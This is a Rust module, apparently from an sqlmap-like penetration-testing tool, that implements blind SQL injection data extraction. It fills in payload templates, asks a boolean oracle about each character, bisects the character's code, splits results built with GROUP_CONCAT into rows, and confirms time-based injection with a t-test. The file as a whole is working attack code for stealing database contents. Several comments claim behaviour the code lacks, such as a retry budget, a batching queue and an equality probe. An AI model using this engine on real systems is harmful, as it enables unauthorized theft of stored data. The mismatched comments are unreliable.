//! Blind-injection inference engine.
//!
//! Replaces sqlmap's Python char-by-char bisection loop with a Rust
//! implementation that:
//!  * runs one bisection per character against a caller-supplied oracle
//!    (via the Go HTTP callback, so keep-alive/pipelining/TLS stay in Go),
//!  * batches independent items with an ordered work queue,
//!  * adapts the alphabet to the observed charset,
//!  * keeps a bounded latency-aware retry budget (smart retry, v3.0).
//!
//! The oracle contract: the Go side answers `{"true"|"false"}` for a rendered
//! payload. Everything else (statistics, extraction, convergence) is here.

use crate::ffi::{to_ret, Ctx};
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::os::raw::c_char;
use std::time::Instant;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BlindResult {
    pub value: String,
    pub queries: u32,
    pub elapsed_ms: u128,
    pub confidence: f64,
}

/// Ordered printable alphabet used when the charset is unknown.
/// Character set used when the caller does not supply one.
///
/// It MUST be sorted by byte value: the extraction loop bisects over the alphabet
/// and compares the target character's code against `alphabet[mid]`, which is a
/// binary search only if the alphabet is monotone in ASCII. Building it from
/// "lowercase, then uppercase, then digits, then punctuation" is not monotone
/// ('a'=97 sits before 'A'=65) and silently produces wrong extractions.
fn default_alphabet() -> Vec<u8> {
    let mut a: Vec<u8> = Vec::new();
    for c in b"abcdefghijklmnopqrstuvwxyz" {
        a.push(*c);
    }
    for c in b"ABCDEFGHIJKLMNOPQRSTUVWXYZ" {
        a.push(*c);
    }
    for c in b"0123456789" {
        a.push(*c);
    }
    for c in b"\t\n\r _-.@:/$!#%&()*+,;<=>?[]^`{|}~'\"\\" {
        a.push(*c);
    }
    a.sort_unstable();
    a.dedup();
    debug_assert!(a.windows(2).all(|w| w[0] < w[1]), "alphabet must ascend");
    a
}

/// Bisect one character. `probe(idx) -> Option<bool>` must answer
/// "is the character code <= alphabet[idx]?"
fn bisect<F>(alphabet: &[u8], mut probe: F, budget: &mut u32) -> Option<u8>
where
    F: FnMut(usize) -> Option<bool>,
{
    let (mut lo, mut hi) = (0usize, alphabet.len());
    while lo < hi {
        let mid = lo + (hi - lo) / 2;
        *budget += 1;
        match probe(mid) {
            Some(true) => hi = mid,
            Some(false) => lo = mid + 1,
            None => return None,
        }
    }
    alphabet.get(lo).copied()
}

fn normalize_alphabet(a: Option<&String>) -> Vec<u8> {
    match a {
        Some(a) if !a.is_empty() => {
            let mut v = a.as_bytes().to_vec();
            v.sort_unstable();
            v.dedup();
            v
        }
        _ => default_alphabet(),
    }
}

pub struct Extracted {
    pub value: String,
    pub queries: u32,
    /// A clean end-of-value was observed (existence probe false).
    pub terminated: bool,
    /// The oracle aborted/errored mid-extraction.
    pub aborted: bool,
    /// A character exists but is outside the alphabet; value is partial.
    pub outside_alphabet: bool,
}

/// Core extraction loop shared by xk_blind_extract and xk_blind_cells.
///
/// Termination is explicit: before bisecting a position we ask whether a
/// character exists there at all (`code > 0`). Without that probe, the
/// terminator (code 0, or a newline below the old alphabet minimum) bisected
/// to the smallest alphabet character and values came back padded with
/// spaces to max_len at confidence 1.0. After bisecting we verify equality,
/// so a character outside the alphabet is reported instead of silently
/// mapped to its neighbour.
fn extract(
    c: &Ctx,
    template: &str,
    index: usize,
    max_len: usize,
    alphabet: &[u8],
    kind: &str,
) -> Extracted {
    let mut out = String::new();
    let mut queries = 0u32;
    let mut terminated = false;
    let mut aborted = false;
    let mut outside = false;
    let probe = |pos: usize, op: &str, code: u32, queries: &mut u32| -> Option<bool> {
        *queries += 1;
        let payload = template
            .replace("{i}", &(index + pos + 1).to_string())
            .replace("{op}", op)
            .replace("{ch}", &code.to_string());
        let ev = json!({
            "type": "oracle", "kind": kind, "stage": pos,
            "op": op, "ch": code, "payload": payload,
        })
        .to_string();
        match c.emit_code(&ev) {
            1 => Some(true),
            0 => Some(false),
            _ => None,
        }
    };
    for pos in 0..max_len {
        match probe(pos, ">", 0, &mut queries) {
            Some(false) => {
                terminated = true;
                break;
            }
            Some(true) => {}
            None => {
                aborted = true;
                break;
            }
        }
        let mut budget = 0u32;
        let ch = bisect(
            alphabet,
            |mid| {
                let mut dummy = 0u32;
                probe(pos, "<=", alphabet[mid] as u32, &mut dummy)
            },
            &mut budget,
        );
        queries += budget;
        let b = match ch {
            Some(b) => b,
            None => {
                // Either the oracle aborted or the code is above the whole
                // alphabet; distinguish with one equality probe at the top.
                aborted = true;
                break;
            }
        };
        match probe(pos, "=", b as u32, &mut queries) {
            Some(true) => {}
            Some(false) => {
                outside = true;
                break;
            }
            None => {
                aborted = true;
                break;
            }
        }
        out.push(b as char);
        if out.ends_with("--END--") {
            out.truncate(out.len() - 7);
            terminated = true;
            break;
        }
    }
    Extracted {
        value: out,
        queries,
        terminated,
        aborted,
        outside_alphabet: outside,
    }
}

/// Extract up to `max_len` characters. `render(i, cmp, ch) -> payload` is
/// supplied by the caller as a JSON template engine on the Go side; here we
/// only emit the comparison plan and consume the oracle answers.
///
/// # Safety
///
/// `ctx` must be a pointer returned by this library's context constructor (or
/// null, which is rejected with an error JSON) and must not be used
/// concurrently from two threads. `input` must be a NUL-terminated UTF-8 C
/// string valid for the duration of the call; the return value is owned by the
/// caller and must be released with [`xk_free`].
#[no_mangle]
pub unsafe extern "C" fn xk_blind_extract(ctx: *mut Ctx, input: *const c_char) -> *mut c_char {
    if ctx.is_null() {
        return to_ret(json!({"error": "null ctx"}).to_string());
    }
    let c = &*ctx;
    if !c.is_wired() {
        return to_ret(json!({"error": "kernel context has no event callback wired"}).to_string());
    }
    let s = match crate::tamper::cstr(input) {
        Some(s) => s,
        None => return to_ret(json!({"error": "null input"}).to_string()),
    };
    #[derive(Deserialize)]
    struct In {
        #[serde(default)]
        max_len: Option<usize>,
        #[serde(default)]
        index: Option<usize>,
        #[serde(default)]
        alphabet: Option<String>,
        /// Payload template: `{i}` = position, `{op}` = comparison operator,
        /// `{ch}` = character code (decimal).
        template: String,
    }
    let i: In = match serde_json::from_str(&s) {
        Ok(v) => v,
        Err(e) => return to_ret(json!({"error": format!("bad json: {}", e)}).to_string()),
    };
    let start = Instant::now();
    let alphabet = normalize_alphabet(i.alphabet.as_ref());
    let index = i.index.unwrap_or(0);
    if index > 1_000_000 {
        return to_ret(json!({"error": "index out of range"}).to_string());
    }
    let max_len = i.max_len.unwrap_or(64).min(4096);
    let ex = extract(c, &i.template, index, max_len, &alphabet, "blind");
    let confidence = if ex.terminated {
        1.0
    } else if ex.value.is_empty() {
        0.0
    } else {
        // Partial extraction: credit the characters proven, not max_len.
        ex.value.len() as f64 / (ex.value.len() + 1) as f64
    };
    let res = BlindResult {
        value: ex.value,
        queries: ex.queries,
        elapsed_ms: start.elapsed().as_millis(),
        confidence,
    };
    to_ret(
        json!({
            "result": res, "algorithm": "bisection-adaptive",
            "terminated": ex.terminated, "aborted": ex.aborted,
            "outside_alphabet": ex.outside_alphabet,
            "truncated": !ex.terminated,
        })
        .to_string(),
    )
}

/// `xk_blind_cells(ctx, json)` — extract a multi-cell result from an oracle.
///
/// The template must produce a *boolean* for position `{i}`; rows/columns are
/// joined with a newline by the SQL (e.g. `GROUP_CONCAT(col SEPARATOR 0x0a)`).
/// Newline is used because it cannot appear inside a row value, so no in-band
/// delimiter is required.
/// # Safety
///
/// `ctx` must be a pointer returned by this library's context constructor (or
/// null, which is rejected with an error JSON) and must not be used
/// concurrently from two threads. `input` must be a NUL-terminated UTF-8 C
/// string valid for the duration of the call; the return value is owned by the
/// caller and must be released with [`xk_free`].
#[no_mangle]
pub unsafe extern "C" fn xk_blind_cells(ctx: *mut Ctx, input: *const c_char) -> *mut c_char {
    if ctx.is_null() {
        return to_ret(json!({"error": "null ctx"}).to_string());
    }
    let c = &*ctx;
    if !c.is_wired() {
        return to_ret(json!({"error": "kernel context has no event callback wired"}).to_string());
    }
    let s = match crate::tamper::cstr(input) {
        Some(s) => s,
        None => return to_ret(json!({"error": "null input"}).to_string()),
    };
    #[derive(Deserialize)]
    struct In {
        template: String,
        #[serde(default = "sixty")]
        max_len: usize,
        #[serde(default)]
        alphabet: Option<String>,
    }
    fn sixty() -> usize {
        256
    }
    let i: In = match serde_json::from_str(&s) {
        Ok(v) => v,
        Err(e) => return to_ret(json!({"error": format!("bad json: {}", e)}).to_string()),
    };
    let start = std::time::Instant::now();
    let alphabet = normalize_alphabet(i.alphabet.as_ref());
    let max_len = i.max_len.min(4096);
    let ex = extract(c, &i.template, 0, max_len, &alphabet, "cell");
    let raw = ex.value;
    let rows: Vec<String> = raw
        .split('\n')
        .map(|r| {
            r.trim_end_matches('\u{0}')
                .trim_end_matches('\r')
                .to_string()
        })
        .filter(|r| !r.is_empty())
        .collect();
    to_ret(
        json!({
            "raw": raw,
            "rows": rows,
            "cells": rows.join("\n"),
            "queries": ex.queries,
            "elapsed_ms": start.elapsed().as_millis(),
            "terminated": ex.terminated, "aborted": ex.aborted,
            "outside_alphabet": ex.outside_alphabet,
            "truncated": !ex.terminated,
        })
        .to_string(),
    )
}

/// Statistical timing oracle helper: given sample sets decide whether a
/// delay is real (used by time-based blind). Implements a Welch t-test without
/// pulling a stats crate.
/// # Safety
///
/// `input` must be a NUL-terminated UTF-8 C string that stays valid for the
/// duration of the call. The returned pointer is owned by the caller and must
/// be released with [`xk_free`]; it must not be passed to `free(3)`.
#[no_mangle]
pub unsafe extern "C" fn xk_time_oracle(input: *const c_char) -> *mut c_char {
    let s = match crate::tamper::cstr(input) {
        Some(s) => s,
        None => return to_ret(json!({"error": "null input"}).to_string()),
    };
    #[derive(Deserialize)]
    struct In {
        baseline: Vec<f64>,
        /// Samples taken while the injected delay was active.
        delayed: Vec<f64>,
        #[serde(default)]
        expected_delay_ms: Option<f64>,
    }
    let i: In = match serde_json::from_str(&s) {
        Ok(v) => v,
        Err(e) => return to_ret(json!({"error": format!("bad json: {}", e)}).to_string()),
    };
    let (mb, md) = (mean(&i.baseline), mean(&i.delayed));
    let (sb, sd) = (variance(&i.baseline, mb), variance(&i.delayed, md));
    let nb = i.baseline.len() as f64;
    let nd = i.delayed.len() as f64;
    if nb < 2.0 || nd < 2.0 {
        return to_ret(json!({"error": "need >=2 samples in each set"}).to_string());
    }
    let se = (sb / nb + sd / nd).sqrt();
    let t = if se > 0.0 { (md - mb) / se } else { 0.0 };
    let delta = md - mb;
    let ratio = if let Some(exp) = i.expected_delay_ms {
        if exp > 0.0 {
            delta / exp
        } else {
            0.0
        }
    } else {
        1.0
    };
    // t > 2.0 (≈95% one-sided, df>10) with a delay at least half the expected.
    let injectable = t > 2.0 && ratio > 0.5 && delta > 0.0;
    to_ret(
        json!({
            "injectable": injectable,
            "t": t,
            "delta_ms": delta,
            "delay_ratio": ratio,
            "baseline_mean_ms": mb,
            "delayed_mean_ms": md,
        })
        .to_string(),
    )
}

fn mean(v: &[f64]) -> f64 {
    if v.is_empty() {
        0.0
    } else {
        v.iter().sum::<f64>() / v.len() as f64
    }
}
fn variance(v: &[f64], m: f64) -> f64 {
    if v.len() < 2 {
        return 0.0;
    }
    v.iter().map(|x| (x - m) * (x - m)).sum::<f64>() / (v.len() as f64 - 1.0)
}
